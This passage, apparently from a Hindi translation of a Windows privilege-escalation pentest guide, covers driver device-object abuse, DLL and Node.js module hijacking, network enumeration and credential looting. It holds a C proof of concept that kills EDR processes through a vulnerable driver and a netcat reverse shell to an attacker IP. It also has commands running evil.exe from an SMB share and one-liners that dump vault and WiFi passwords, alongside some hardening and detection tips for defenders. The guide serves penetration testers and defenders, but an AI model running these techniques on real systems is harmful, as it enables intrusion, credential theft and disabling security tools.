- **`REG_BINARY`**: बड़े बाइनरी डेटा के लिए, डायरेक्ट मोड `EntryContext` में पहले `LONG` को साइन किए गए बफ़र आकार के रूप में मानता है। यदि पहले `REG_DWORD` रीड से दोबारा इस्तेमाल किए गए स्केलर में हमलावर-नियंत्रित **ऋणात्मक** मान रह जाता है, तो अगली `REG_BINARY` क्वेरी हमलावर के बाइट्स को सीधे आस-पास के स्टैक स्लॉट्स पर कॉपी कर देती है। अक्सर कॉलबैक पॉइंटर को पूरी तरह ओवरराइट करने का यह सबसे साफ़ तरीका होता है।

खोज के लिए मज़बूत पैटर्न: **बिना रीइनिशियलाइज़ किए, एक ही स्टैक वेरिएबल में अलग-अलग प्रकार की रजिस्ट्री रीड करना**। `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, दोबारा इस्तेमाल किए गए `EntryContext` पॉइंटर्स, और ऐसे कोड पाथ खोजें जहाँ पहली रजिस्ट्री रीड यह नियंत्रित करती हो कि दूसरी रीड होगी या नहीं।

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>डिवाइस ऑब्जेक्ट्स पर FILE_DEVICE_SECURE_OPEN सेट न होने का दुरुपयोग (LPE + EDR को निष्क्रिय करना)

कुछ हस्ताक्षरित तृतीय-पक्ष ड्राइवर IoCreateDeviceSecure के ज़रिए मज़बूत SDDL के साथ अपना डिवाइस ऑब्जेक्ट बनाते हैं, लेकिन DeviceCharacteristics में FILE_DEVICE_SECURE_OPEN सेट करना भूल जाते हैं। इस फ़्लैग के बिना, जब डिवाइस को ऐसे पाथ से खोला जाता है जिसमें एक अतिरिक्त कॉम्पोनेंट हो, तो सुरक्षित DACL लागू नहीं होता। इससे कोई भी गैर-विशेषाधिकार प्राप्त उपयोगकर्ता इस तरह के नेमस्पेस पाथ का इस्तेमाल करके हैंडल प्राप्त कर सकता है:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aकुछ भी
- \\ .\\amsdk\\anyfile (एक वास्तविक घटना से)

डिवाइस खोल पाने के बाद, ड्राइवर द्वारा उपलब्ध कराए गए विशेषाधिकार-प्राप्त IOCTL का LPE और छेड़छाड़ के लिए दुरुपयोग किया जा सकता है। वास्तविक मामलों में देखी गई क्षमताओं के उदाहरण:
- मनमानी प्रक्रियाओं के लिए पूर्ण-पहुँच वाले हैंडल लौटाना (टोकन चोरी / DuplicateTokenEx/CreateProcessAsUser के ज़रिए SYSTEM शेल)।
- बिना किसी प्रतिबंध के रॉ डिस्क को पढ़ना/लिखना (ऑफ़लाइन छेड़छाड़, बूट-टाइम पर स्थायित्व बनाए रखने की तरकीबें)।
- मनमानी प्रक्रियाओं को समाप्त करना, जिनमें Protected Process/Light (PP/PPL) भी शामिल हैं। इससे कर्नेल के ज़रिए यूज़र लैंड से AV/EDR को निष्क्रिय किया जा सकता है।

न्यूनतम PoC पैटर्न (यूज़र मोड):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

डेवलपर्स के लिए बचाव के उपाय
- DACL से प्रतिबंधित किए जाने वाले डिवाइस ऑब्जेक्ट बनाते समय हमेशा FILE_DEVICE_SECURE_OPEN सेट करें।
- विशेषाधिकार-प्राप्त ऑपरेशनों के लिए कॉलर का कॉन्टेक्स्ट सत्यापित करें। प्रक्रिया समाप्त करने या हैंडल लौटाने की अनुमति देने से पहले PP/PPL जाँच जोड़ें।
- IOCTL पर पाबंदियाँ लगाएँ (एक्सेस मास्क, METHOD_*, इनपुट सत्यापन) और सीधे कर्नेल विशेषाधिकारों के बजाय ब्रोकर-आधारित मॉडल पर विचार करें।

रक्षकों के लिए पहचान संबंधी सुझाव
- संदिग्ध डिवाइस नामों (उदा., \\ .\\amsdk*) को यूज़र मोड से खोलने और दुरुपयोग के संकेत देने वाले विशिष्ट IOCTL क्रमों पर नज़र रखें।
- Microsoft की कमज़ोर ड्राइवरों की ब्लॉकलिस्ट लागू करें (HVCI/WDAC/Smart App Control) और अपनी अनुमति/अस्वीकृति सूचियाँ बनाए रखें।


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH के ज़रिए DLL हाइजैकिंग

यदि आपको **PATH में मौजूद किसी फ़ोल्डर के भीतर लिखने की अनुमति** है, तो आप किसी प्रक्रिया द्वारा लोड की जाने वाली DLL को हाइजैक करके **विशेषाधिकार बढ़ा** सकते हैं।<sup>[[2]](#references)</sup>

PATH के सभी फ़ोल्डरों की अनुमतियाँ जाँचें:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

इस जाँच का दुरुपयोग कैसे करें, इसकी अधिक जानकारी के लिए:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>`C:\node_modules` के ज़रिए Node.js / Electron मॉड्यूल रिज़ॉल्यूशन हाइजैक करना

यह **Windows के अनियंत्रित खोज-पथ** का एक रूपांतर है, जो **Node.js** और **Electron** ऐप्लिकेशन को तब प्रभावित करता है, जब वे `require("foo")` जैसे बेयर इंपोर्ट करते हैं और अपेक्षित मॉड्यूल **मौजूद नहीं होता**।<sup>[[20]](#references)</sup>

Node पैकेजों को खोजने के लिए डायरेक्टरी ट्री में ऊपर की ओर जाता है और हर पैरेंट में `node_modules` फ़ोल्डर जाँचता है। Windows पर यह खोज ड्राइव रूट तक पहुँच सकती है, इसलिए `C:\Users\Administrator\project\app.js` से लॉन्च किया गया ऐप्लिकेशन अंततः यहाँ खोज कर सकता है:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

अगर कोई **कम विशेषाधिकार वाला उपयोगकर्ता** `C:\node_modules` बना सकता है, तो वह वहाँ दुर्भावनापूर्ण `foo.js` (या पैकेज फ़ोल्डर) रख सकता है और किसी **अधिक विशेषाधिकार वाली Node/Electron प्रक्रिया** द्वारा गुम निर्भरता को रिज़ॉल्व किए जाने की प्रतीक्षा कर सकता है। पेलोड पीड़ित प्रक्रिया के सुरक्षा संदर्भ में चलता है, इसलिए जब भी लक्ष्य एडमिनिस्ट्रेटर के रूप में, उन्नत विशेषाधिकार वाले शेड्यूल किए गए टास्क/सर्विस रैपर से, या अपने-आप शुरू होने वाले विशेषाधिकार-प्राप्त डेस्कटॉप ऐप से चलता है, तो यह **LPE** बन जाता है।

यह खास तौर पर इन स्थितियों में आम है:

- किसी निर्भरता को `optionalDependencies` में घोषित किया गया हो<sup>[[22]](#references)</sup>
- कोई तृतीय-पक्ष लाइब्रेरी `require("foo")` को `try/catch` में लपेटती हो और विफलता के बाद भी आगे बढ़ती हो
- किसी पैकेज को प्रोडक्शन बिल्ड से हटा दिया गया हो, पैकेजिंग के दौरान शामिल न किया गया हो, या इंस्टॉल न हो पाया हो
- कमज़ोर `require()` मुख्य ऐप्लिकेशन कोड के बजाय निर्भरता ट्री में गहराई में मौजूद हो

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>कमज़ोर लक्ष्यों की तलाश

रिज़ॉल्यूशन पथ की पुष्टि करने के लिए **Procmon** का इस्तेमाल करें:<sup>[[23]](#references)</sup>

- `Process Name` = लक्षित एक्ज़ीक्यूटेबल (`node.exe`, Electron ऐप EXE, या रैपर प्रक्रिया) के अनुसार फ़िल्टर करें
- `Path` में `contains` `node_modules` के अनुसार फ़िल्टर करें
- `NAME NOT FOUND` और `C:\node_modules` के अंतर्गत अंतिम सफल ओपन पर ध्यान दें

अनपैक की गई `.asar` फ़ाइलों या ऐप्लिकेशन स्रोतों में कोड-समीक्षा के लिए उपयोगी पैटर्न:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>दुरुपयोग

1. Procmon या स्रोत की समीक्षा से **गुम पैकेज का नाम** पहचानें।
2. अगर रूट लुकअप डायरेक्टरी पहले से मौजूद न हो, तो उसे बनाएँ:

```powershell
mkdir C:\node_modules
```

3. ठीक अपेक्षित नाम वाला मॉड्यूल वहाँ रखें:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. पीड़ित ऐप्लिकेशन को चलाएँ। अगर ऐप्लिकेशन `require("foo")` करने की कोशिश करता है और वैध मॉड्यूल मौजूद नहीं है, तो Node `C:\node_modules\foo.js` लोड कर सकता है।

इस पैटर्न में आने वाले गुम वैकल्पिक मॉड्यूल के वास्तविक उदाहरणों में `bluebird` और `utf-8-validate` शामिल हैं, लेकिन दोबारा इस्तेमाल की जा सकने वाली चीज़ **तकनीक** है: ऐसा कोई भी **गुम बेयर इंपोर्ट** खोजें जिसे विशेषाधिकार-प्राप्त Windows Node/Electron प्रक्रिया रिज़ॉल्व करेगी।

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>पता लगाने और सुरक्षा मज़बूत करने के सुझाव

- जब कोई उपयोगकर्ता `C:\node_modules` बनाए या वहाँ नई `.js` फ़ाइलें/पैकेज लिखे, तो अलर्ट दें।
- उच्च-अखंडता वाली प्रक्रियाओं को `C:\node_modules\*` से पढ़ते हुए खोजें।
- उत्पादन परिवेश में रनटाइम की सभी निर्भरताएँ शामिल करें और `optionalDependencies` के उपयोग का ऑडिट करें।
- तीसरे पक्ष के कोड में बिना सूचना देने वाले `try { require("...") } catch {}` पैटर्न की समीक्षा करें।
- यदि लाइब्रेरी इसका समर्थन करती है, तो वैकल्पिक जाँच बंद करें (उदाहरण के लिए, कुछ `ws` डिप्लॉयमेंट `WS_NO_UTF_8_VALIDATE=1` के साथ पुराने `utf-8-validate` प्रोब से बच सकते हैं)।

## <span class="translation-source-anchor" id="network"></span>नेटवर्क

### <span class="translation-source-anchor" id="shares"></span>शेयर

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>hosts फ़ाइल

जाँचें कि hosts फ़ाइल में अन्य ज्ञात कंप्यूटर हार्डकोड किए गए हैं या नहीं

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>नेटवर्क इंटरफ़ेस और DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>खुले पोर्ट

बाहर से **प्रतिबंधित सेवाओं** की जाँच करें

```bash
netstat -ano #Opened ports?
```

स्थानीय लिसनर के लिए, उसके PID का मिलान प्रक्रिया के स्वामी, निष्पादन योग्य फ़ाइल के पथ, और उसे शुरू करने वाली किसी सेवा या शेड्यूल किए गए कार्य से करें। रिमोट-कंट्रोल सेवा अपने डेस्कटॉप उपयोगकर्ता के रूप में तभी पहुँच दे सकती है, जब उसका प्रमाणीकरण और कमांड नियंत्रण इसकी अनुमति दें। उच्चतर विशेषाधिकार वाले खाते के रूप में चलने वाला कस्टम TCP अनुप्रयोग समीक्षा का अलग लक्ष्य है: लिसनर और बाइनरी का पथ केवल शुरुआती सुराग हैं, जबकि प्रमाणीकरण के बाद मेमोरी करप्शन के ज़रिए हमला करने के लिए उसी विशिष्ट बाइनरी और उस तक पहुँचने वाले इनपुट का विश्लेषण आवश्यक है। यदि कोई उजागर पोर्ट किसी सिस्टम प्रक्रिया का लगता है, तो बैकएंड सेवा का निर्धारण करने से पहले इसकी तुलना [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) से करें; केवल फ़ॉरवर्डिंग नियम से यह साबित नहीं होता कि गंतव्य तक पहुँचा जा सकता है या वह असुरक्षित है।

### <span class="translation-source-anchor" id="routing-table"></span>रूटिंग तालिका

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP तालिका

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>फ़ायरवॉल नियम

[**फ़ायरवॉल से जुड़े कमांड के लिए यह पृष्ठ देखें**](../basic-cmd-for-pentesters.md#firewall) **(नियमों की सूची बनाएँ, नियम बनाएँ, बंद करें, बंद करें...)**

नेटवर्क की गणना के लिए और[ कमांड यहाँ](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>लिनक्स के लिए विंडोज़ सबसिस्टम (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

बाइनरी `bash.exe` यहाँ भी मिल सकती है `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe`

यदि आपको root उपयोगकर्ता मिल जाए, तो आप किसी भी पोर्ट पर सुन सकते हैं (पहली बार पोर्ट पर सुनने के लिए `nc.exe` का उपयोग करने पर GUI के ज़रिए पूछा जाएगा कि क्या `nc` को फ़ायरवॉल द्वारा अनुमति दी जानी चाहिए)।

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

bash को आसानी से root के रूप में शुरू करने के लिए, आप `--default-user root` आज़मा सकते हैं

आप `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` फ़ोल्डर में `WSL` फ़ाइल सिस्टम देख सकते हैं

WSL के अंदर Linux का `root` होना अपने आप Windows Administrator अधिकार नहीं देता। यदि वर्तमान Windows पहचान किसी वितरण के फ़ाइल सिस्टम को पढ़ सकती है, तो शेल-इतिहास फ़ाइलों (जिसमें `/root/.bash_history` भी शामिल है) की समीक्षा करें कि कहीं उनमें ऐसे कमांड तो दर्ज नहीं हैं जिनसे क्रेडेंशियल रिकॉर्ड हुए हों; अधिकार-वृद्धि के लिए फिर भी उच्च-अधिकार वाले वैध खाते और अनुमत प्रमाणीकरण मार्ग की आवश्यकता होती है। `LocalState\rootfs` लेआउट पुराने WSL इंस्टॉलेशन पर लागू होता है; WSL 2 में वितरण आम तौर पर [`ext4.vhdx` वर्चुअल डिस्क](https://learn.microsoft.com/en-us/windows/wsl/disk-space) में संग्रहीत होता है, इसलिए पहले वास्तविक वितरण और संग्रहण पथ की पहचान करें। स्वचालित गणना के दौरान इतिहास की सामग्री दिखाने से बचें।

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows क्रेडेंशियल

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon क्रेडेंशियल

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

`DefaultUserName` और `DefaultDomainName` को खाता-संदर्भ मानें, क्रेडेंशियल नहीं। गैर-रिक्त `DefaultPassword` या `AltDefaultPassword` मान रजिस्ट्री में सादे-पाठ में मौजूद जानकारी का निष्कर्ष है। यदि `AutoAdminLogon=1` है, लेकिन कोई सादा-पाठ पासवर्ड पढ़ा नहीं जा सकता, तो यह केवल एक सुराग है: [Sysinternals Autologon पासवर्ड को LSA सीक्रेट के रूप में संग्रहीत कर सकता है](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), और सामान्य रजिस्ट्री रीड से यह साबित नहीं होता कि वह सीक्रेट मौजूद है या उसे प्राप्त किया जा सकता है। क्रेडेंशियल उजागर होने की सूचना देने से पहले पहुँच-अधिकारों और वास्तविक लॉगऑन कॉन्फ़िगरेशन की समीक्षा करें।

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>क्रेडेंशियल मैनेजर / Windows वॉल्ट

से [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows Vault सर्वर, वेबसाइटों और अन्य प्रोग्रामों के लिए उपयोगकर्ता क्रेडेंशियल संग्रहीत करता है, जिनका उपयोग **Windows** **उपयोगकर्ताओं को स्वचालित रूप से लॉग इन करने** के लिए कर सकता है। पहली नज़र में ऐसा लग सकता है कि उपयोगकर्ता Facebook, Twitter या Gmail जैसी साइटों के क्रेडेंशियल संग्रहीत कर सकते हैं और ब्राउज़र से स्वचालित रूप से लॉग इन करवा सकते हैं, लेकिन यह ऐसे काम नहीं करता।

Windows Vault ऐसे क्रेडेंशियल संग्रहीत करता है जिनसे Windows उपयोगकर्ताओं को स्वचालित रूप से लॉग इन कर सकता है, यानी कोई भी **Windows एप्लिकेशन जिसे किसी संसाधन तक पहुँचने के लिए क्रेडेंशियल चाहिए** (सर्वर या वेबसाइट) **इस Credential Manager** और Windows Vault का उपयोग कर सकता है और उपयोगकर्ताओं के हर बार उपयोगकर्ता नाम और पासवर्ड दर्ज करने के बजाय दिए गए क्रेडेंशियल इस्तेमाल कर सकता है।

जब तक एप्लिकेशन Credential Manager के साथ इंटरैक्ट नहीं करते, मुझे नहीं लगता कि वे किसी दिए गए संसाधन के क्रेडेंशियल इस्तेमाल कर सकते हैं। इसलिए, यदि आपका एप्लिकेशन वॉल्ट का उपयोग करना चाहता है, तो उसे किसी तरह **क्रेडेंशियल मैनेजर से संवाद करके डिफ़ॉल्ट संग्रहण वॉल्ट से उस संसाधन के क्रेडेंशियल माँगने** चाहिए।

मशीन पर संग्रहीत क्रेडेंशियल सूचीबद्ध करने के लिए `cmdkey` का उपयोग करें।

```bash
cmdkey /list
Currently stored credentials:
 Target: Domain:interactive=WORKGROUP\Administrator
 Type: Domain Password
 User: WORKGROUP\Administrator
```

फिर सहेजे गए क्रेडेंशियल इस्तेमाल करने के लिए `runas` को `/savecred` विकल्प के साथ उपयोग कर सकते हैं। निम्न उदाहरण SMB शेयर के माध्यम से रिमोट बाइनरी चलाता है।

```bash
runas /savecred /user:WORKGROUP\Administrator "\\10.XXX.XXX.XXX\SHARE\evil.exe"
```

दिए गए क्रेडेंशियल के सेट के साथ `runas` का उपयोग करना।

```bash
C:\Windows\System32\runas.exe /env /noprofile /user:<username> <password> "c:\users\Public\nc.exe -nc <attacker-ip> 4444 -e cmd.exe"
```

ध्यान दें कि mimikatz, lazagne, [credentialfileview](https://www.nirsoft.net/utils/credentials_file_view.html), [VaultPasswordView](https://www.nirsoft.net/utils/vault_password_view.html), या [Empire Powershells मॉड्यूल](https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/dumpCredStore.ps1) से।

### <span class="translation-source-anchor" id="uwp-passwordvault--credential-locker"></span>UWP PasswordVault / क्रेडेंशियल लॉकर

आधुनिक Windows UWP अनुप्रयोग, Microsoft Edge और आधुनिक सिस्टम सेवाएँ प्रमाणीकरण टोकन और सादे-पाठ पासवर्ड Universal Windows Platform (UWP) `PasswordVault` में संग्रहीत करती हैं (जो `vaultcmd` में `Web Credentials` के रूप में भी उपलब्ध है)। यह संग्रहण स्थान सत्र-अलगाव वाला है और इसे प्रशासनिक या `SeDebugPrivilege` अधिकारों के बिना मूल रूप से डिक्रिप्ट किया जा सकता है।

संग्रहीत सभी उपयोगकर्ता नामों और सादे-पाठ पासवर्ड को तुरंत निकालने और डिक्रिप्ट करने के लिए, उपयोगकर्ता के सक्रिय सत्र में यह PowerShell कमांड चलाएँ:

```ps1
[void][Windows.Security.Credentials.PasswordVault,Windows.Security.Credentials,ContentType=WindowsRuntime]; $v = New-Object Windows.Security.Credentials.PasswordVault; $v.RetrieveAll() | ForEach-Object { try { $_.RetrievePassword(); $_ } catch {} } | Select-Object Resource, UserName, Password | Format-List
```

### DPAPI

**Data Protection API (DPAPI)** डेटा के सममित एन्क्रिप्शन की एक विधि प्रदान करता है। इसका उपयोग मुख्यतः Windows ऑपरेटिंग सिस्टम में असममित निजी कुंजियों के सममित एन्क्रिप्शन के लिए किया जाता है। यह एन्क्रिप्शन एन्ट्रॉपी में महत्वपूर्ण योगदान देने के लिए उपयोगकर्ता या सिस्टम के रहस्य का लाभ उठाता है।

**DPAPI, उपयोगकर्ता के लॉगिन रहस्यों से प्राप्त सममित कुंजी के माध्यम से कुंजियों का एन्क्रिप्शन सक्षम करता है**। सिस्टम एन्क्रिप्शन वाले मामलों में, यह सिस्टम के डोमेन प्रमाणीकरण रहस्यों का उपयोग करता है।

DPAPI का उपयोग करके एन्क्रिप्ट की गई उपयोगकर्ता RSA कुंजियाँ `%APPDATA%\Microsoft\Protect\{SID}` निर्देशिका में संग्रहीत होती हैं, जहाँ `{SID}` उपयोगकर्ता के [सुरक्षा पहचानकर्ता](https://en.wikipedia.org/wiki/Security_Identifier) को दर्शाता है। **DPAPI कुंजी, जो उसी फ़ाइल में उपयोगकर्ता की निजी कुंजियों की सुरक्षा करने वाली मास्टर कुंजी के साथ रखी होती है**, आमतौर पर 64 बाइट के यादृच्छिक डेटा से बनी होती है। (ध्यान दें कि इस निर्देशिका तक पहुँच प्रतिबंधित है, जिससे CMD में `dir` कमांड के ज़रिए इसकी सामग्री की सूची देखना संभव नहीं होता, हालाँकि PowerShell के माध्यम से सूची देखी जा सकती है)।

```bash
Get-ChildItem  C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem  C:\Users\USER\AppData\Local\Microsoft\Protect\
```

इसे डिक्रिप्ट करने के लिए, उपयुक्त आर्ग्युमेंट (`/pvk` या `/rpc`) के साथ **mimikatz मॉड्यूल** `dpapi::masterkey` का उपयोग किया जा सकता है।

**मास्टर पासवर्ड से सुरक्षित क्रेडेंशियल फ़ाइलें** आमतौर पर यहाँ स्थित होती हैं:

```bash
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
dir C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

डिक्रिप्ट करने के लिए, उपयुक्त `/masterkey` के साथ **mimikatz मॉड्यूल** `dpapi::cred` का उपयोग किया जा सकता है।\
यदि आपके पास रूट अधिकार हैं, तो `sekurlsa::dpapi` मॉड्यूल से **मेमोरी** में मौजूद अनेक DPAPI **मास्टर कुंजियाँ** **निकाली** जा सकती हैं।


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>PowerShell क्रेडेंशियल

**PowerShell क्रेडेंशियल** का उपयोग अक्सर **स्क्रिप्टिंग** और स्वचालन कार्यों में एन्क्रिप्ट किए गए क्रेडेंशियल सुविधाजनक रूप से संग्रहीत करने के लिए किया जाता है। क्रेडेंशियल **DPAPI** द्वारा सुरक्षित होते हैं, जिसका आमतौर पर अर्थ है कि उन्हें केवल उसी कंप्यूटर पर वही उपयोगकर्ता डिक्रिप्ट कर सकता है जिस पर वे बनाए गए थे।

निर्यात किए गए क्रेडेंशियल का फ़ाइल नाम मनमाना हो सकता है या उसका पथ `.xml` हो सकता है। जब किसी स्क्रिप्ट या फ़ाइल सूची में ऐसा कोई क्रेडेंशियल मिले, तो `C:\Users` मान लेने के बजाय खाते की वास्तविक प्रोफ़ाइल निर्देशिका पता करें: [Windows प्रोफ़ाइलों को किसी दूसरी जगह रख सकता है](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory)। पढ़ी जा सकने वाली फ़ाइल केवल एक सुराग है; [Windows का `Export-Clixml` एन्क्रिप्ट किए गए क्रेडेंशियल को निर्यात करने वाले उपयोगकर्ता और कंप्यूटर से बाँधता है](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), और पुनर्प्राप्त किए गए किसी भी खाते के पास लक्षित सेवा पर अलग से वैध अधिकार होने चाहिए। नियमित गणना के दौरान एन्क्रिप्ट किए गए या सादे-पाठ मानों को प्रदर्शित किए बिना, पहले पथों और ACL की जाँच करें।

फ़ाइल में मौजूद PS क्रेडेंशियल को **डिक्रिप्ट** करने के लिए आप यह कर सकते हैं:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>वाई-फ़ाई

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>सहेजे गए RDP कनेक्शन

आप उन्हें `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
 पर और `HKCU\Software\Microsoft\Terminal Server Client\Servers\` में पा सकते हैं

### <span class="translation-source-anchor" id="recently-run-commands"></span>हाल ही में चलाए गए कमांड

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**रिमोट डेस्कटॉप क्रेडेंशियल मैनेजर**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

उपयुक्त `/masterkey` के साथ **Mimikatz** मॉड्यूल `dpapi::rdg` का उपयोग करके **किसी भी .rdg फ़ाइल को डिक्रिप्ट करें**\
Mimikatz मॉड्यूल `sekurlsa::dpapi` से आप मेमोरी से **कई DPAPI मास्टरकी निकाल सकते हैं**

**mRemoteNG एक अलग कनेक्शन स्टोर का उपयोग करता है।** `%APPDATA%\mRemoteNG` और उपयोगकर्ता के Documents में पढ़े जा सकने वाले XML की जाँच करें, जिनमें `config.xml` जैसे सामान्य नाम वाली फ़ाइलें भी शामिल हैं। किसी XML फ़ाइल को क्रेडेंशियल संबंधी सुराग मानने से पहले कनेक्शन स्कीमा और एन्क्रिप्ट किए गए `Password` एट्रिब्यूट की पहचान करें। संग्रहीत मान DPAPI/RDCMan पासवर्ड नहीं है; इसे पुनर्प्राप्त करना फ़ाइल की एन्क्रिप्शन सेटिंग और इस बात पर निर्भर करता है कि कस्टम मास्टर पासवर्ड का उपयोग किया गया था या नहीं। व्यापक खोज के दौरान एन्क्रिप्ट किए गए मानों को प्रिंट करने से बचें।

**Remote Desktop Plus प्रोफ़ाइल एक्सपोर्ट** भी उपयोगकर्ता निर्देशिकाओं या साझा प्रशासन फ़ोल्डर में पढ़ने योग्य हो सकते हैं। पुराने `profiles.xml` एक्सपोर्ट में `Data/Profile` प्रविष्टियाँ होती हैं, जिनमें `ProfileName`, `Password` और `Secure` एलिमेंट शामिल होते हैं। गैर-रिक्त पासवर्ड एलिमेंट को क्रेडेंशियल संबंधी सुराग मानें, लेकिन उसे प्रिंट न करें और न ही यह मानें कि वह सादा टेक्स्ट है: [विक्रेता के नोट्स](https://www.donkz.nl/) के अनुसार, प्रोफ़ाइल सुरक्षा को उसे बनाने वाले खाते और कंप्यूटर से जोड़ा जा सकता है, या कम सख्त तरीके से कॉन्फ़िगर किया जा सकता है। उस पर भरोसा करने से पहले फ़ाइल के स्रोत और पुनर्प्राप्ति की शर्तों की पुष्टि करें।

### <span class="translation-source-anchor" id="sticky-notes"></span>स्टिकी नोट्स

लोग अक्सर Windows वर्कस्टेशन पर StickyNotes ऐप का उपयोग **पासवर्ड सहेजने** और अन्य जानकारी रखने के लिए करते हैं, यह जाने बिना कि यह एक डेटाबेस फ़ाइल है। यह फ़ाइल `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` पर स्थित है और इसे खोजना और जाँचना हमेशा उचित है।

